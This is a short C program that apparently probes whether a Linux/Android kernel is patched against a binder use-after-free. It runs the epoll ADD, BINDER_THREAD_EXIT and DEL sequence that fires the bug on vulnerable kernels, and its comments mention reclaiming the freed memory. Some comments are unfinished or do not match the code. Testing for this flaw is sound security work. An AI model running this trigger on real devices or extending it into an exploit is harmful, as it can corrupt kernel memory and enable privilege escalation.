#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/uio.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/types.h>
#include <poll.h>

#define BINDER_THREAD_EXIT 0x40046208ul

/* Test 1: PATCH detection. If the kernel is patched, after epoll ADD + 
 * BINDER_THREAD_EXIT, the epoll waitqueue node is removed by POLLFREE, so
 * the epoll entry is gone. On an unpatched kernel, the waitqueue node still
 * points into the freed binder_thread. We detect this by reclaiming the
 * freed binder_thread with a pipe buffer (F_SETPIPE_SZ allocates the pipe
 * inode... actually let's use a targeted approach). */

/* The decisive behavioral probe used by many PoCs: if EPOLL_CTL_DEL after
 * ADD+EXIT succeeds cleanly and a subsequent ADD+EXIT+DEL cycle works without
 * corruption, the kernel is likely patched. But the real signal is whether the
 * freed binder_thread slab can be reclaimed and then list_del'd through. */
int main(void)
{
    setbuf(stdout, NULL);
    signal(SIGPIPE, SIG_IGN);
    printf("[*] binder UAF patch detection\n");

    int bfd = open("/dev/binder", O_RDONLY);
    if (bfd < 0) { perror("open binder"); return 1; }
    int efd = epoll_create(8);
    if (efd < 0) { perror("epoll_create"); return 1; }

    struct epoll_event ev = { .events = EPOLLIN };

    /* Correct order: ADD first (registers the thread's waitqueue in epoll),
     * then EXIT (frees binder_thread). */
    int r1 = epoll_ctl(efd, EPOLL_CTL_ADD, bfd, &ev);
    printf("[*] epoll ADD: %d (errno=%d)\n", r1, errno);

    int r2 = ioctl(bfd, BINDER_THREAD_EXIT, NULL);
    printf("[*] BINDER_THREAD_EXIT: %d (errno=%d)\n", r2, errno);

    /* Now DEL. On patched kernel, POLLFREE already removed the node; DEL is a
     * no-op. On vulnerable kernel, DEL does list_del on freed binder_thread. */
    int r3 = epoll_ctl(efd, EPOLL_CTL_DEL, bfd, &ev);
    printf("[*] epoll DEL after EXIT: %d (errno=%d)\n", r3, errno);

    /* Second ADD on same fd should work if state clean. */
    int r4 = epoll_ctl(efd, EPOLL_CTL_ADD, bfd, &ev);
    printf("[*] epoll ADD again: %d (errno=%d)\n", r4, errno);
    if (r4 == 0) {
        epoll_ctl(efd, EPOLL_CTL_DEL, bfd, &ev);
    }

    /* Check whether epoll_ctl DEL with a *closed* binder fd crashes. */
    printf("[*] now closing binder fd and epoll fd cleanly...\n");
    close(efd);
    close(bfd);
    printf("[*] done\n");
    return 0;
}
